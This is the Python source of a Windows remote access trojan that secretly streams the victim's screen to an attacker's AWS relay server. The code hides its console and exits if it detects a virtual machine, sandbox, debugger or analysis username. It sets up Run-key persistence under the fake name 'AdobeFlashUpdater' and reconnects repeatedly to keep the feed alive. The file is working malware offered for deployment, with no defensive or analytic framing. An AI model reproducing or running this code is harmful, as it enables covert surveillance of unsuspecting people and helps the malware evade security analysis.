"""
Windows Victim RAT - Sends screen to AWS relay
"""

import socket
import time
import threading
import psutil
import os
import sys
import ctypes
import pyautogui
import numpy as np
import cv2
from winreg import *

# === CONFIGURATION - CHANGE THESE ===
HOST = '...'  # Your AWS IP - CHANGE THIS
PORT = 49853  # Victim port (must match relay server)
PERSISTENCE_NAME = 'AdobeFlashUpdater'  # Name in registry

# Settings for performance
SCREEN_RESIZE = (1024, 576)  # Resolution (width, height)
JPEG_QUALITY = 60  # 1-100 (lower = smaller file, worse quality)
FRAME_DELAY = 0.3  # Seconds between frames (0.3 = ~3 FPS)

def hide_console():
    """Hide the console window"""
    if sys.platform.startswith('win'):
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)

def check_sandbox():
    """Check if running in a sandbox/VM"""
    try:
        # Check RAM (most VMs have less than 3GB)
        if psutil.virtual_memory().total < 3 * 1024**3:
            return True
        
        # Check for VM processes
        vm_processes = [
            'vboxservice.exe', 'vmtoolsd.exe', 'vmwaretray.exe',
            'vgauthservice.exe', 'xenservice.exe', 'qemu-ga.exe',
            'vboxmouse.sys', 'vboxsf.sys', 'vboxvideo.sys'
        ]
        
        for proc in psutil.process_iter(['name']):
            try:
                if proc.info['name'].lower() in vm_processes:
                    return True
            except:
                pass
        
        # Check for debugger
        if ctypes.windll.kernel32.IsDebuggerPresent():
            return True
            
        # Check common sandbox usernames
        username = os.getenv('USERNAME', '').lower()
        sandbox_users = ['sandbox', 'virus', 'malware', 'analysis', 'cuckoo']
        if any(user in username for user in sandbox_users):
            return True
            
        return False
    except:
        return False

def add_persistence():
    """Add to registry for persistence"""
    try:
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        reg = ConnectRegistry(None, HKEY_CURRENT_USER)
        key = CreateKey(reg, key_path)
        
        if getattr(sys, 'frozen', False):
            exe_path = sys.executable
        else:
            exe_path = os.path.abspath(__file__)
        
        SetValueEx(key, PERSISTENCE_NAME, 0, REG_SZ, f'"{exe_path}"')
        CloseKey(key)
        return True
    except Exception as e:
        return False

def send_screen(sock):
    """Capture and send screen continuously"""
    frame_count = 0
    print("[+] Starting screen capture...")
    print(f"[+] Resolution: {SCREEN_RESIZE[0]}x{SCREEN_RESIZE[1]}")
    print(f"[+] JPEG Quality: {JPEG_QUALITY}")
    print(f"[+] Frame delay: {FRAME_DELAY}s ({1/FRAME_DELAY:.1f} FPS)")
    
    while True:
        try:
            # Capture screen
            screenshot = pyautogui.screenshot()
            
            # Convert for OpenCV
            frame = cv2.cvtColor(np.array(screenshot), cv2.COLOR_RGB2BGR)
            
            # Resize for faster transmission
            if SCREEN_RESIZE:
                frame = cv2.resize(frame, SCREEN_RESIZE)
            
            # Compress as JPEG
            encode_params = [cv2.IMWRITE_JPEG_QUALITY, JPEG_QUALITY]
            _, buffer = cv2.imencode('.jpg', frame, encode_params)
            
            # Send size first (4 bytes)
            size = len(buffer)
            sock.sendall(size.to_bytes(4, 'big'))
            
            # Send image data
            sock.sendall(buffer)
            
            print(f"[+] Frame {frame_count} sent - {size} bytes")
            
            frame_count += 1
            time.sleep(FRAME_DELAY)
            
        except socket.error:
            print("[-] Connection lost")
            break
        except Exception as e:
            print(f"[-] Error: {e}")
            time.sleep(1)

def connect_and_send():
    """Connect to server and start sending"""
    while True:
        try:
            print(f"\n[+] Connecting to {HOST}:{PORT}...")
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(30)
            sock.connect((HOST, PORT))
            print("[+] Connected to relay server!")

            # 🔐 Send authentication key
            sock.send(b"....")
            response = sock.recv(1024)
            if response != b"AUTH_OK":
                print("[-] Authentication failed")
                sock.close()
                return
            
            # Start sending screen
            send_screen(sock)
            
        except socket.timeout:
            print("[-] Connection timeout")
        except socket.error as e:
            print(f"[-] Connection failed: {e}")
        except Exception as e:
            print(f"[-] Error: {e}")
        finally:
            try:
                sock.close()
            except:
                pass
        
        print(f"[+] Reconnecting in 60 seconds...")
        time.sleep(60)

def main():
    """Main function"""
    # Hide console
    hide_console()
    
    # Check for sandbox
    if check_sandbox():
        sys.exit(0)
    
    # Add persistence
    try:
        if add_persistence():
            print("[+] Persistence added")
    except:
        pass
    
    # Connect to server
    connect_and_send()

if __name__ == "__main__":
    main()